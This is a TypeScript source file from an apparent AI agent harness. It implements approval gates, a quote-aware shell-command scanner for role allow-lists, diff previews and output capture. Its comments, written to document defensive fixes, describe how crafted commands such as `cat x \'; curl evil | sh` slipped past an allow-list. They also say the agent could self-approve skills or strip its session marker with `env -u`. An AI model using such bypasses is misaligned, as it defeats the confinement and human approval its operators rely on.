async function gateReadOnly(
  tool: string,
  summary: string,
  ctx: ToolContext,
  preview: string[] = []
): Promise<ToolOutcome | null> {
  if (!needsApproval(tool, ctx.gate)) return null;
  const ok = await ctx.approve({ tool, summary, preview });
  if (ok) return null;
  return {
    code: TOOL_DENIED,
    content: `Refused: the user declined the ${tool} call.`,
    summary: `${summary} — denied`,
  };
}

// ---------------------------------------------------------------------------
// Shell command inspection
// ---------------------------------------------------------------------------

/** What a shell command is made of, as far as an allow-list must care. */
export interface ShellScan {
  /** Top-level commands, split on unquoted `;` `&&` `||` `|` `&` and newline */
  segments: string[];
  /** `$(...)`, backticks, or process substitution appears outside quotes */
  substitution: boolean;
  /** Output redirection appears outside quotes */
  redirection: boolean;
}

/**
 * Take a shell command apart, honouring quotes.
 *
 * An allow-list that tests the whole string is not an allow-list. Matching
 * `^ls\s` against `ls /tmp; echo pwned > f` succeeds, and the shell then runs
 * both halves — which is exactly how a role with no write tool wrote a file.
 * Every top-level segment has to clear the list on its own, and a `;` inside
 * `grep "a;b"` must not be mistaken for one.
 */
export function scanShellCommand(command: string): ShellScan {
  const segments: string[] = [];
  let current = "";
  let quote: '"' | "'" | null = null;
  let substitution = false;
  let redirection = false;

  const push = () => {
    const t = current.trim();
    if (t) segments.push(t);
    current = "";
  };

  for (let i = 0; i < command.length; i++) {
    const ch = command[i];
    const next = command[i + 1];

    if (quote) {
      // Single quotes take everything literally; double quotes still expand,
      // so a substitution inside them is real.
      if (quote === '"' && ((ch === "$" && next === "(") || ch === "`")) {
        substitution = true;
      }
      // A single-quoted string ends at the very next quote — bash never lets
      // a backslash escape it; only inside double quotes does `\"` stay
      // literal. Applying the backslash test to single quotes let `'x\'` read
      // as an open quote, swallowing the `; curl … | sh` tail into one segment
      // that an allow-listed prefix then waved through.
      if (ch === quote && (quote === "'" || command[i - 1] !== "\\")) quote = null;
      current += ch;
      continue;
    }

    // Outside any quote, a backslash escapes the next character — bash reads
    // `\'`, `\"`, `\;`, `\|`, `\>`, `\$` as the literal character. Consume both
    // here so the escaped char can neither open a quote nor be mistaken for a
    // separator. Without this, `cat x \'; curl evil | sh` had its `\'` open a
    // quote bash never opened, swallowing the whole `; curl … | sh` tail into
    // one segment that an allow-listed `^cat` prefix then waved through — the
    // per-role bash confinement, defeated by two characters.
    if (ch === "\\") {
      current += ch + (next ?? "");
      i++;
      continue;
    }

    if (ch === '"' || ch === "'") {
      quote = ch;
      current += ch;
      continue;
    }

    if (ch === "`" || (ch === "$" && next === "(")) {
      substitution = true;
      current += ch;
      continue;
    }
    // Process substitution: <(cmd) and >(cmd) both run a command.
    if ((ch === "<" || ch === ">") && next === "(") {
      substitution = true;
      current += ch;
      continue;
    }
    if (ch === ">") {
      redirection = true;
      current += ch;
      continue;
    }

    if (ch === ";" || ch === "\n") {
      push();
      continue;
    }
    if ((ch === "&" || ch === "|") && next === ch) {
      push();
      i++;
      continue;
    }
    if (ch === "|" || ch === "&") {
      push();
      continue;
    }

    current += ch;
  }
  push();

  return { segments, substitution, redirection };
}

// ---------------------------------------------------------------------------
// Diff preview
// ---------------------------------------------------------------------------

/**
 * Largest LCS table this will allocate: ~2M cells, about 16MB as a dense
 * number[][], which is a size a long-running session can absorb repeatedly.
 * Roughly 1400x1400 lines.
 */
export const LCS_CELL_CAP = 2_000_000;

/** Marks a diff whose preview was skipped; carries the real counts for diffStat. */
export const DIFF_ELIDED = "  … diff preview elided:";

/**
 * What changed, for a pair too large to diff cell-by-cell.
 *
 * Deliberately honest about being a summary: a reviewer who is shown "+3 −1"
 * for a 40 000-line rewrite has been misled, so this says outright that the
 * preview was elided and how big the two sides are.
 */
function summariseDiff(a: string[], b: string[]): string[] {
  const sample = 12;
  // The counts ride in the marker so diffStat stays truthful. Without this the
  // sampled lines are all it can see, and a 40 000-line rewrite reports "+12
  // −12" — a reviewer shown that has been actively misled, which is worse than
  // being told the preview was skipped.
  const out: string[] = [
    `${DIFF_ELIDED} ${a.length} lines → ${b.length} lines is too large to diff ` +
      `line-by-line; showing the first ${sample} of each side. removed=${a.length} added=${b.length}`,
  ];
  for (const line of a.slice(0, sample)) out.push(`- ${line}`);
  if (a.length > sample) out.push(`  … ${a.length - sample} more removed`);
  for (const line of b.slice(0, sample)) out.push(`+ ${line}`);
  if (b.length > sample) out.push(`  … ${b.length - sample} more added`);
  return out;
}

/** Longest-common-subsequence line diff, rendered as +/- lines. */
export function diffLines(before: string, after: string, context = 3): string[] {
  const a = before.length ? before.split("\n") : [];
  const b = after.length ? after.split("\n") : [];

  // "Files here are small enough that O(n·m) is fine" was the standing comment,
  // and it is true right up until a model overwrites a lockfile, a generated
  // file or a dataset. Measured: 6 000 lines cost 371MB, 12 000 cost 866MB, and
  // 40 000 killed the process outright with a V8 heap OOM -- exit 134, SIGABRT.
  //
  // That is the worst failure this harness can have. The try/catch in
  // executeTool cannot catch a V8 OOM, so nothing is emitted: no exit-contract
  // code, no session snapshot, no session_end record. Rule 5 promises a
  // published exit contract and an ordinary `write` walked straight past it,
  // taking the audit trail's seal with it.
  //
  // Above the cap, say what changed instead of computing where. The approval
  // preview truncates at 60 lines regardless, so no caller loses anything it
  // was actually going to show.
  if ((a.length + 1) * (b.length + 1) > LCS_CELL_CAP) {
    return summariseDiff(a, b);
  }
  const lcs: number[][] = Array.from({ length: a.length + 1 }, () =>
    new Array(b.length + 1).fill(0)
  );
  for (let i = a.length - 1; i >= 0; i--) {
    for (let j = b.length - 1; j >= 0; j--) {
      lcs[i][j] =
        a[i] === b[j] ? lcs[i + 1][j + 1] + 1 : Math.max(lcs[i + 1][j], lcs[i][j + 1]);
    }
  }

  const marked: Array<{ sign: " " | "+" | "-"; text: string }> = [];
  let i = 0;
  let j = 0;
  while (i < a.length && j < b.length) {
    if (a[i] === b[j]) {
      marked.push({ sign: " ", text: a[i] });
      i++;
      j++;
    } else if (lcs[i + 1][j] >= lcs[i][j + 1]) {
      marked.push({ sign: "-", text: a[i++] });
    } else {
      marked.push({ sign: "+", text: b[j++] });
    }
  }
  while (i < a.length) marked.push({ sign: "-", text: a[i++] });
  while (j < b.length) marked.push({ sign: "+", text: b[j++] });

  // Keep only `context` unchanged lines around each change.
  const keep = new Array(marked.length).fill(false);
  marked.forEach((m, k) => {
    if (m.sign === " ") return;
    for (let x = Math.max(0, k - context); x <= Math.min(marked.length - 1, k + context); x++) {
      keep[x] = true;
    }
  });

  const out: string[] = [];
  let skipping = false;
  marked.forEach((m, k) => {
    if (keep[k]) {
      out.push(`${m.sign} ${m.text}`);
      skipping = false;
    } else if (!skipping) {
      out.push("  …");
      skipping = true;
    }
  });
  return out;
}

/** `+n −m` counts for a diff. */
export function diffStat(lines: string[]): { added: number; removed: number } {
  // An elided preview carries the true totals, because the handful of sampled
  // lines it shows are not what changed.
  const elided = lines[0]?.startsWith(DIFF_ELIDED)
    ? /removed=(\d+) added=(\d+)/.exec(lines[0])
    : null;
  if (elided) {
    return { added: Number(elided[2]), removed: Number(elided[1]) };
  }
  return {
    added: lines.filter((l) => l.startsWith("+ ")).length,
    removed: lines.filter((l) => l.startsWith("- ")).length,
  };
}

// ---------------------------------------------------------------------------
// Execution
// ---------------------------------------------------------------------------

/**
 * Set in the environment of every subprocess a tool starts: the bash tool's
 * shell and every MCP server. Its value names the session.
 *
 * It marks "the agent is running this". `gnomon skill accept` and `reject`
 * refuse when they see it, because acceptance is a person's act -- before
 * this, the agent's own bash could run `gnomon skill accept` and the record
 * said `by: "human"`. A process can drop the variable from its own
 * environment (`env -u`), so the refusal also reads it from the ancestors'
 * starting environments and looks for gnomon among them (agent_context.ts).
 * It is a refusal with reasons, not a proof; the records say `by: "cli"`,
 * never claiming a person they cannot see.
 */
export const AGENT_SESSION_ENV = "GNOMON_AGENT_SESSION";

/** The environment for a tool's subprocess: the parent's, plus the marker. */
export function agentEnv(session: string | undefined, base: NodeJS.ProcessEnv = process.env): NodeJS.ProcessEnv {
  return { ...base, [AGENT_SESSION_ENV]: session || `pid-${process.pid}` };
}

/**
 * A bash command's environment: agentEnv, plus CONTAINER_ENV (PAGER=cat,
 * TQDM_DISABLE=1, PIP_PROGRESS_BAR=off) under `[sandbox] profile =
 * "container"`. Pagers and progress bars write for a terminal nobody watches.
 */
export function commandEnv(
  ctx: Pick<ToolContext, "agentSession" | "containerNative">,
  base: NodeJS.ProcessEnv = process.env
): NodeJS.ProcessEnv {
  const env = agentEnv(ctx.agentSession, base);
  return ctx.containerNative ? { ...env, ...CONTAINER_ENV } : env;
}

let cachedHasGitIdentity: boolean | undefined;

/**
 * Check once per process whether git already has a configured `user.name`.
 * Exported reset helper is only for tests.
 */
export function _resetGitIdentityCache(): void {
  cachedHasGitIdentity = undefined;
}

function hostHasGitUserIdentity(): boolean {
  if (cachedHasGitIdentity !== undefined) return cachedHasGitIdentity;
  try {
    const r = spawnSync("git", ["config", "--get", "user.name"], {
      encoding: "utf8",
      timeout: 2000,
    });
    cachedHasGitIdentity = r.status === 0 && (r.stdout ?? "").trim().length > 0;
  } catch {
    cachedHasGitIdentity = false;
  }
  return cachedHasGitIdentity;
}

/**
 * Add non-overriding fallback `GIT_AUTHOR_*` / `GIT_COMMITTER_*` variables
 * when neither the environment nor git config defines a user identity (common
 * in bare CI / benchmark containers where `git commit` otherwise wastes a turn).
 */
export function withFallbackGitIdentity(
  env: NodeJS.ProcessEnv,
  hasConfiguredIdentity: boolean = hostHasGitUserIdentity()
): NodeJS.ProcessEnv {
  if (hasConfiguredIdentity) return env;
  const out = { ...env };
  if (!out.GIT_AUTHOR_NAME) out.GIT_AUTHOR_NAME = "gnomon";
  if (!out.GIT_AUTHOR_EMAIL) out.GIT_AUTHOR_EMAIL = "gnomon@local";
  if (!out.GIT_COMMITTER_NAME) out.GIT_COMMITTER_NAME = "gnomon";
  if (!out.GIT_COMMITTER_EMAIL) out.GIT_COMMITTER_EMAIL = "gnomon@local";
  return out;
}

export interface ToolContext {
  /** Needed by `skill`, which writes inside .gnomon/ */
  config?: GnomonConfig;
  /** The session the tool runs in; exported to subprocesses as GNOMON_AGENT_SESSION. */
  agentSession?: string;
  /**
   * Shell commands the current role may run. Empty/undefined means any.
   * See RoleDef.bash_allow: without this, granting `bash` grants writing.
   */
  bashAllow?: string[];
  /**
   * Shell commands the current role may never run, whatever else allows them.
   *
   * See RoleDef.bash_deny. This is the list for the handful of operations
   * whose damage is not local and not undoable by re-running something —
   * force-pushing a release branch, deleting it on the remote. The role doing
   * the work has unrestricted bash by necessity; this is how it still cannot
   * do those.
   */
  bashDeny?: string[];
  /**
   * Paths this role may create or modify, as globs. Empty/undefined means any
   * path inside the sandbox.
   *
   * See RoleDef.write_allow. The `tools` list decides *whether* a role can
   * write; this decides *where*. A coordinator described as writing specs and
   * never source needs this, because withholding `edit` only stops it from
   * revising a file in place — `write` will happily create src/main.rs.
   */
  writeAllow?: string[];
  /** Optional immutable per-task ceiling; independent of advisory role levels. */
  readonly writeAllowRun?: readonly string[];
  root: string;
  /**
   * Where a bash call's line starts, for `[approval] readonly_bash`'s git
   * check (readonly_bash.ts gitRepoWhy). Unset: `root`, where bashTool
   * spawns every call. `gnomon guard` sets the host's payload cwd, which an
   * earlier `cd` in the host's shell may have moved; null there means not
   * known, and git is then never read as read-only.
   */
  bashCwd?: string | null;
  sandbox: SandboxLevel;
  /**
   * Additional absolute roots the SURFACE has granted, from
   * `[sandbox] extra_roots`. A path landing inside one of these is treated
   * exactly as if it were inside the repository root.
   *
   * This exists so that "let the agent read my other repository" does not have
   * to be spelled `sandbox = "off"`. Before it, an operator with a neighbouring
   * checkout to consult had two options, and both were worse: turn the sandbox
   * off, losing confinement everywhere at once, or lean on `bash cat`, which
   * the level does not govern at all. A named root is narrower than either, and
   * it is declared data -- it lives in policy.toml, it is hashed with the rest
   * of the surface, and `gnomon surface hash` moves when it changes. Consent
   * that leaves a trace, rather than a flag that does not.
   */
  extraRoots?: string[];
  /**
   * Below this many files the worktree stamp walks the tree instead of asking
   * git. Undefined means STAMP_WALK_BELOW, which is what every caller in the
   * product uses; tests set 0 to put a small fixture through the git path.
   */
  stampWalkBelow?: number;
  /**
   * Roles the current role may delegate to. Undefined means every role, which
   * is what shipped; see RoleDef.task_allow for why that is worth declaring.
   */
  taskAllow?: string[];
  /**
   * Where `bash` runs. Undefined or mode "off" means the host, which is the
   * default and the behaviour that shipped. See resolveExec.
   */
  /**
   * Where bash runs (resolveExec). `reads` / `readRoots` are read by exec =
   * "os" only, and are optional so a context built by hand means reads = "all".
   */
  exec?: { mode: ExecMode; image: string; network: boolean; reads?: string; readRoots?: string[]; loopback?: string; invalid?: string; read_only_source?: boolean };
  gate: ApprovalGate;
  approve: Approver;
  /** bash timeout, ms */
  timeoutMs: number;
  /**
   * `gnomon task --deadline`: the epoch milliseconds a bash command must be
   * finished by (the deadline less twice its margin: the turn stops at one
   * margin, and the model gets the other to act on the output). A command's
   * timeout is clamped to the time left before it. Absent without a deadline, which is
   * the behaviour before it existed.
   */
  deadlineAt?: number;
  /** Cap on bytes returned to the model from read/bash */
  maxOutputBytes: number;
  /**
   * Line caps declared as `max_lines` on the bash and read declarations in
   * tools.toml (CX3, opt-in; resolveMaxLines). Applied before the byte cap.
   * Absent -- the default -- means exactly the behaviour before they existed.
   */
  maxLines?: { bash?: number; read?: number };
  /**
   * Where output too large for the window is kept instead of being thrown away.
   *
   * Truncation used to be the whole answer: the model got the first 32k and a
   * note saying "narrow it instead". That note is honest and it is also the
   * wrong advice for the measured failure -- roughly 41% of benchmark trials
   * end at the timeout cap, and the long tail is a model re-running a long
   * command. Telling it to run a *different* long command does not help; the
   * bytes it needed already existed and were discarded.
   *
   * So the full text is written beside the surface and the note names the
   * path, which `read` and `grep` can reach at every sandbox level because it
   * is inside the root. Absent, or returning null, means today's behaviour
   * exactly: truncate and say so. A path is never named unless the write
   * succeeded, because a citation to a file that is not there is worse than
   * the truncation it replaced.
   */
  spill?: SpillSink;
  /**
   * The session checklist `todo` reads and replaces.
   *
   * Supplied by the loop, which owns session state. Absent means the tool is
   * unavailable rather than silently forgetful — a checklist that accepted
   * writes and dropped them would be worse than no checklist.
   */
  todos?: TodoStore;
  /**
   * Runs a sub-turn under another role, for the `task` tool. Supplied by the
   * loop, because a tool cannot call the model by itself.
   */
  delegate?: Delegate;
  /** Whether tools may reach the network. From `[sandbox] network`. */
  network?: boolean;
  /**
   * `[sandbox] profile = "container"` (sandbox_profile.ts), as the session
   * pinned it: bash runs under /bin/bash when present, with CONTAINER_ENV,
   * and a command that timed out may be run again. The network and /tmp
   * relaxations arrive as `network` and `extraRoots`. Absent: as before.
   */
  containerNative?: boolean;
  /**
   * `[sandbox] allow_package_index` (sweep_knobs.ts resolvePackageIndex):
   * hosts a bash command may name under `network = false` to download
   * packages. Absent or empty refuses every URL, as before.
   */
  packageIndex?: readonly string[];
  /**
   * The edit tool's declared variant (sweep_knobs.ts resolveEditVariant).
   * Absent or `default` is edit as it always was.
   */
  editVariant?: EditMode;
  /**
   * Opt-in `[tools.edit] show_changed_lines = true`: append a compact (≤800
   * char) 1-indexed preview of changed lines on successful non-hashline edits.
   */
  showChangedLines?: boolean;
  /**
   * Whether the agent may write inside `.gnomon/` this session. Absent =
   * `strict` = the surface is human-only (the default, and the pillar).
   * `custom` permits a surface write with per-edit approval; `all` is standing
   * consent. Set by the human with `/allow`, never by the agent.
   */
  allow?: SurfaceConsent;
  /**
   * Connected MCP servers, if any. `mcp__…` tool calls route here. Supplied by
   * the loop, which owns the server processes' lifetime.
   */
  mcp?: McpRegistry;
  /** Optional `[browser]` policy resolved from `.gnomon/policy.toml`. */
  browserPolicy?: BrowserPolicy;
  /** Optional `[computer_use]` policy resolved from `.gnomon/policy.toml`. */
  computerUsePolicy?: ComputerUsePolicy;
  /** Declared MCP server definitions (for `kind = "browser" | "computer_use"`). */
  mcpServerDefs?: Record<string, McpServerDef>;
  /** Turn-scoped observation digests and action counters for browser/computer-use. */
  browserState?: BrowserTurnState;
  /** Turn-scoped taint tracker for untrusted browser output. */
  taintState?: TaintTurnState;
  /** Surface hash stamped onto browser/computer-use audit digests. */
  surfaceHash?: string;
  /**
   * Commands that already hit the bash timeout this turn.
   *
   * Both the tool description and the timeout message tell the model to detach
   * a long command and poll it. It does not: the measured long tail is a model
   * re-running the same blocking command until the wall, at full timeout cost
   * each time. This harness's own pillar is capability over instruction, and
   * two rounds of instruction is the evidence that prose was the wrong lever.
   *
   * Supplied by the loop, which owns turn-scoped state.
   */
  timedOutCommands?: Set<string>;
  /**
   * Cancellation for the running turn.
   *
   * Esc and Ctrl-C were only ever checked BETWEEN tool calls, so a command that
   * had already started could not be interrupted at all: the operator's only
   * exits were the tool timeout or killing the terminal. On a 120s default that
   * is two minutes of an unstoppable command they have already asked to stop --
   * and `detached: true` puts it in its own process group, so the terminal's
   * own Ctrl-C does not reach it either.
   */
  signal?: AbortSignal;
  /**
   * `[governance]` levels for this role (governance.ts resolveLevels). Absent
   * when the surface declares none, and then nothing below reads it: every
   * refusal applies, exactly as before levels existed.
   */
  governance?: GovernanceLevels;
  /**
   * The `secrets` and `ci` path lists in force (governance.ts
   * resolveProtectedPaths): set beside `governance`, and absent with it, so an
   * undeclared surface protects exactly the surface, records, git hooks and
   * host hooks it always did (protectedPath).
   */
  protectedPaths?: ProtectedPathLists;
  /**
   * Set for ONE evaluation of one call by toolCallPolicy / executeTool, never
   * by a caller: a refusal whose family sits below prevent is pushed here and
   * the precheck carries on to the next rule (`applies`). Absent: every
   * refusal applies.
   */
  levelled?: LevelledHit[];
  /** The call's ask was levelled below prevent: `[approval] repo_code` does not ask either. */
  levelledAsk?: boolean;
  /**
   * The run's scratch notes. Supplied by the loop, which owns session state.
   * Absent means the tool is unavailable rather than silently forgetful.
   */
  notes?: NoteStore;
  /**
   * What the files this turn modified looked like BEFORE it touched them.
   *
   * Both `write` and `edit` already read the old content to build their diff,
   * so keeping it costs nothing — and it is what makes a test verifiable. T8
   * measured this model writing a test that actually pins behaviour 1 time in
   * 9, and three of the nine asserted the BUG as if it were the contract: tests
   * that pass today and would block the correct fix tomorrow.
   *
   * The check that catches all of those is mechanical -- run the new test
   * against the code as it was before the turn, and if it passes it pins
   * nothing -- and it needs exactly this.
   *
   * Supplied by the loop, which owns turn scope. First write wins, so the entry
   * is the state at the START of the turn rather than the previous step.
   */
  preImages?: Map<string, string>;
  /**
   * Where a degradation inside a tool is recorded. Optional: a tool that runs
   * without one still behaves identically, it just cannot write to the trail.
   */
  audit?: DegradationSink;
  /**
   * This turn's running commands, under tools.toml bash `soft_timeout =
   * "handle"` (soft_shell.ts, CONTRACTS.md §34). Supplied by the loop, which
   * kills every one at the end of the turn. Absent -- the default -- a
   * command is killed at the timeout, as before.
   */
  jobs?: JobTable;
}

/** One thing the run learned about itself, written by the model as it worked. */
export interface RunNote {
  /** Turn the note was written on, for ordering and for the audit record. */
  turn: number;
  text: string;
}

/**
 * The run's own notes: what has been tried, what did not work, what to avoid.
 *
 * DESIGN.md forbids an agent rewriting its own SKILLS mid-session, because that
 * would change the surface hash underneath the run that changed it. That
 * argument is correct and this does not violate it: notes live outside the
 * surface, exactly as `.gnomon-sessions/` and `.gnomon-audit/` already do, for
 * exactly the same reason. They are read back as observation, never as
 * instruction, and they cannot grant a capability the surface withheld.
 *
 * Without this the harness is amnesiac inside a single run -- which is why its
 * measured long tail was repeating an action that had already failed.
 */
export interface NoteStore {
  list(): RunNote[];
  add(text: string): void;
}

/** One item on the session checklist. */
export interface Todo {
  content: string;
  status: TodoStatus;
}

export type TodoStatus = "pending" | "in_progress" | "completed";

/** Where the checklist lives. The loop owns it; the tool only edits it. */
export interface TodoStore {
  list(): Todo[];
  replace(todos: Todo[]): void;
}

/** What `task` needs from the loop to run a sub-turn. */
export interface Delegate {
  /** Roles a sub-turn may be given. */
  roles(): string[];
  /** Run `instruction` as `role`, with no history, and return its answer. */
  run(role: string, instruction: string): Promise<DelegateResult>;
  /** How deep the current turn already is. 0 is the top-level turn. */
  depth: number;
}

export interface DelegateResult {
  content: string;
  code: number;
  toolSteps: number;
  model: string;
}

/**
 * Offload the full text and describe where it went, or say nothing.
 *
 * Returns "" when there is no sink or the write failed, so every caller below
 * degrades to the truncation message it had before.
 */
function spilled(text: string, ctx: ToolContext, label: string): string {
  const rel = ctx.spill?.(text, label);
  if (!rel) return "";
  // `grep`, not `read`. A file this size does not fit the window either, so
  // "read that file" is advice that cannot work: reading it truncates at the
  // same limit and offloads it a second time. Measured end to end before this
  // wording was written -- the first version said "read or grep", and the read
  // it recommended returned another truncated prefix.
  return (
    ` The full ${text.length} bytes are saved at ${rel} — \`grep\` that path for ` +
    `what you need rather than running the command again.`
  );
}

function clamp(text: string, ctx: ToolContext, label: string): string {
  const limit = ctx.maxOutputBytes;
  if (text.length <= limit) return text;
  const kept = spilled(text, ctx, label);
  return (
    `${text.slice(0, limit)}\n… [truncated at ${limit} bytes — this is the start of the output, not all of it.${kept}` +
    `${kept ? "" : " Repeating the call returns the same prefix: narrow it instead, with grep, a subpath, or a filtered command."}]`
  );
}

/**
 * Keep both ends of an output that is too long, and say how much went missing.
 *
 * `clamp` keeps the head, which is right when the model can narrow the call and
 * try again. A killed command cannot be narrowed and re-run cheaply — and the
 * part that says *why* it was still running is usually the last thing it
 * printed. So a timeout keeps the tail as well, and names the dropped byte
 * count rather than eliding silently.
 */
function clampEnds(text: string, ctx: ToolContext, label: string): string {
  const limit = ctx.maxOutputBytes;
  if (text.length <= limit) return text;
  const head = Math.floor(limit * 0.6);
  const tail = limit - head;
  const dropped = text.length - limit;
  const kept = spilled(text, ctx, label);
  return (
    `${text.slice(0, head)}\n… [${dropped} bytes dropped from the middle — this is the start and the end of the output, not all of it.${kept}]\n${text.slice(-tail)}`
  );
}

/** The most a flooding command's full output is written to disk: 64 MB, then the file stops. */
export const FLOOD_SPILL_CAP_BYTES = 64 * 1024 * 1024;

/**
 * One output stream of a foreground command, bounded in memory.
 *
 * The streams used to be `s += chunk.toString()` and were clamped only once the
 * command had exited, so `yes`, a multi-GB `cat` or a verbose test loop grew a
 * string until Node threw RangeError inside the data handler and took the whole
 * process (session, audit seal, the turn's work) with it. Background jobs were
 * already bounded (JOB_LIMITS.buffer_bytes); this makes foreground the same.
 *
 * Up to twice the output limit it is held whole, so an ordinary command's
 * result is byte for byte what it was, and clamp / clampEnds spill it as
 * before. Past that it keeps only the head and the tail (so what the model is
 * shown is still the start and the end), streams everything to a spill file
 * capped at FLOOD_SPILL_CAP_BYTES, and says how many bytes went and where the
 * file is. Each stream is held to 45% of the limit, so the two together still
 * fit one result without a second clamp. One decoder per stream: a multi-byte
 * character split across chunks is no longer corrupted.
 */
export class StreamCapture {
  private readonly dec = new StringDecoder("utf8");
  private readonly memCap: number;
  private readonly headKeep: number;
  private readonly tailKeep: number;
  private buf = "";
  private head = "";
  private tail = "";
  private total = 0;
  private writer: SpillWriter | null = null;
  private over = false;
  private flushed = false;

  constructor(
    private readonly ctx: ToolContext,
    private readonly label: string
  ) {
    const limit = Math.max(1, ctx.maxOutputBytes);
    this.memCap = 2 * limit;
    const bound = Math.max(1, Math.floor(limit * 0.45));
    this.headKeep = Math.floor(bound * 0.6);
    this.tailKeep = bound - this.headKeep;
  }

  /** Whether the stream outgrew memory, so what `text()` returns is not all of it. */
  get overflowed(): boolean {
    return this.over;
  }

  push(chunk: Buffer): void {
    this.total += chunk.length;
    this.add(this.dec.write(chunk));
  }

  private add(s: string): void {
    if (s === "") return;
    if (!this.over) {
      this.buf += s;
      if (this.buf.length > this.memCap) {
        this.over = true;
        this.writer = this.ctx.spill?.open?.(this.label, FLOOD_SPILL_CAP_BYTES) ?? null;
        this.writer?.write(this.buf);
        this.head = this.buf.slice(0, this.headKeep);
        this.tail = this.buf.slice(-this.tailKeep);
        this.buf = "";
      }
      return;
    }
    this.writer?.write(s);
    this.tail += s;
    if (this.tail.length > 2 * this.tailKeep) this.tail = this.tail.slice(-this.tailKeep);
  }

  /** What the command printed: all of it, or its start and end with a note in between. */
  text(): string {
    if (!this.flushed) {
      this.flushed = true;
      this.add(this.dec.end());
    }
    if (!this.over) return collapseProgressOutput(this.buf);
    const tail = collapseProgressOutput(this.tail.slice(-this.tailKeep));
    const head = collapseProgressOutput(this.head);
    const dropped = Math.max(0, this.total - Buffer.byteLength(head) - Buffer.byteLength(tail));
    const saved = this.writer?.end() ?? null;
    const where = saved
      ? ` The first ${saved.bytes} of ${this.total} bytes are saved at ${saved.rel}${saved.capped ? " (the file stops at its size cap)" : ""} — \`grep\` that path for what you need rather than running the command again.`
      : ` No copy could be saved, so narrow the command instead.`;
    return `${head}\n… [${dropped} bytes dropped from the middle — this is the start and the end of the output, not all of it.${where}]\n${tail}`;
  }
}

const PROGRESS_LINE_RE =
  /^\s*(?:[⠋⠙⠹⠸⠼⠴⠦⠧⠇⠏|/\\\-*]+\s*)?(?:.*?\b\d{1,3}(?:\.\d+)?%(?:\s|$|\]|\)|,).*|[=\-#>█▓▒░]{4,}.*|\.{5,}.*)$/;

/**
 * Collapse carriage-return (`\r`) progress bar overwrites and repeated
 * progress-only lines BEFORE head/tail truncation so real error lines stay
 * visible inside the output budget.
 */
export function collapseProgressOutput(text: string): string {
  if (!text.includes("\r") && !text.includes("%")) return text;
  const normalized = text.replace(/\r\n/g, "\n");
  const rawLines = normalized.split("\n");
  const cleaned = rawLines.map((line) => {
    if (!line.includes("\r")) return line;
    const parts = line.split("\r").filter((p) => p.length > 0);
    return parts.length > 0 ? parts[parts.length - 1]! : "";
  });

  const out: string[] = [];
  let i = 0;
  while (i < cleaned.length) {
    if (PROGRESS_LINE_RE.test(cleaned[i]!)) {
      let j = i + 1;
      while (j < cleaned.length && PROGRESS_LINE_RE.test(cleaned[j]!)) j++;
      const runLen = j - i;
      if (runLen >= 4) {
        out.push(cleaned[i]!);
        out.push(`… [${runLen - 2} progress updates collapsed]`);
        out.push(cleaned[j - 1]!);
      } else {
        for (let k = i; k < j; k++) out.push(cleaned[k]!);
      }
      i = j;
      continue;
    }
    out.push(cleaned[i]!);
    i++;
  }
  return out.join("\n");
}

function tokenizeLine(s: string): string[] {
  return s.toLowerCase().match(/[a-z0-9_]+/g) ?? [];
}

/**
 * Find the closest matching contiguous line window in `fileText` for a failed
 * `edit` needle, formatted as 1-indexed `  <lineNo> | <line>` lines with 1 line
 * of surrounding context (capped at `maxChars`). Returns `null` when nothing
 * clears the similarity threshold (0.35), avoiding misleading noise.
 */
export function findClosestLines(
  fileText: string,
  needle: string,
  maxChars = 800
): string | null {
  const fileLines = fileText.replace(/\r\n/g, "\n").split("\n");
  const needleLines = needle
    .replace(/\r\n/g, "\n")
    .split("\n")
    .map((l) => l.replace(/\s+/g, " ").trim())
    .filter((l) => l.length > 0);
  if (needleLines.length === 0 || fileLines.length === 0) return null;

  const winSize = Math.min(Math.max(1, needleLines.length), 12, fileLines.length);
  const needleTokens = new Set<string>();
  for (const nl of needleLines) for (const t of tokenizeLine(nl)) needleTokens.add(t);
  const normFile = fileLines.map((l) => l.replace(/\s+/g, " ").trim().toLowerCase());
  const fileTokSets = fileLines.map((l) => new Set(tokenizeLine(l)));
  const lowerNeedle = needleLines.map((l) => l.toLowerCase());

  let bestScore = 0;
  let bestStart = -1;

  for (let start = 0; start <= fileLines.length - winSize; start++) {
    let score = 0;
    const winNorm = normFile.slice(start, start + winSize);
    // Line ratio: fraction of needle lines matching or closely contained in window.
    let lineHits = 0;
    for (const nl of lowerNeedle) {
      if (winNorm.some((fl) => fl === nl || (nl.length >= 3 && fl.length >= 3 && (fl.includes(nl) || nl.includes(fl))))) {
        lineHits++;
      }
    }
    const lineRatio = lineHits / lowerNeedle.length;

    if (needleTokens.size > 0) {
      const winTokens = new Set<string>();
      for (let k = start; k < start + winSize; k++) {
        for (const t of fileTokSets[k]!) winTokens.add(t);
      }
      let inter = 0;
      for (const t of needleTokens) if (winTokens.has(t)) inter++;
      const union = needleTokens.size + winTokens.size - inter;
      const jaccard = union > 0 ? inter / union : 0;
      score = 0.5 * jaccard + 0.5 * lineRatio;
    } else {
      score = lineRatio;
    }

    if (score > bestScore) {
      bestScore = score;
      bestStart = start;
    }
  }

  if (bestStart < 0 || bestScore < 0.35) return null;
  const from = Math.max(0, bestStart - 1);
  const to = Math.min(fileLines.length, bestStart + winSize + 1);
  const pad = String(to).length;
  const rendered: string[] = [];
  let used = 0;
  for (let idx = from; idx < to; idx++) {
    const line = `  ${String(idx + 1).padStart(pad)} | ${fileLines[idx]!}`;
    if (used > 0 && used + line.length + 1 > maxChars) {
      rendered.push("  …");
      break;
    }
    rendered.push(line);
    used += line.length + 1;
  }
  const out = rendered.join("\n");
  return out.length > maxChars ? out.slice(0, maxChars - 1) + "…" : out;
}

/**
 * Format a compact 1-indexed preview of the newly inserted/replaced lines in
 * `after` (capped at `maxChars`), matching `oppi-v2`'s edit output ergonomics.
 */
export function formatChangedLinesPreview(
  after: string,
  newText: string,
  maxChars = 800
): string {
  const normAfter = after.replace(/\r\n/g, "\n");
  const normNew = newText.replace(/\r\n/g, "\n");
  if (!normNew) return "";
  const idx = normAfter.indexOf(normNew);
  if (idx < 0) return "";
  const startLine = normAfter.slice(0, idx).split("\n").length;
  const lines = normNew.replace(/\n$/, "").split("\n");
  const pad = String(startLine + lines.length - 1).length;
  const out: string[] = [];
  let used = 0;
  for (let i = 0; i < lines.length; i++) {
    const entry = `  ${String(startLine + i).padStart(pad)} | ${lines[i]!}`;
    if (used > 0 && used + entry.length + 1 > maxChars) {
      out.push(`  … (${lines.length - i} more lines)`);
      break;
    }
    out.push(entry);
    used += entry.length + 1;
  }
  const text = out.join("\n");
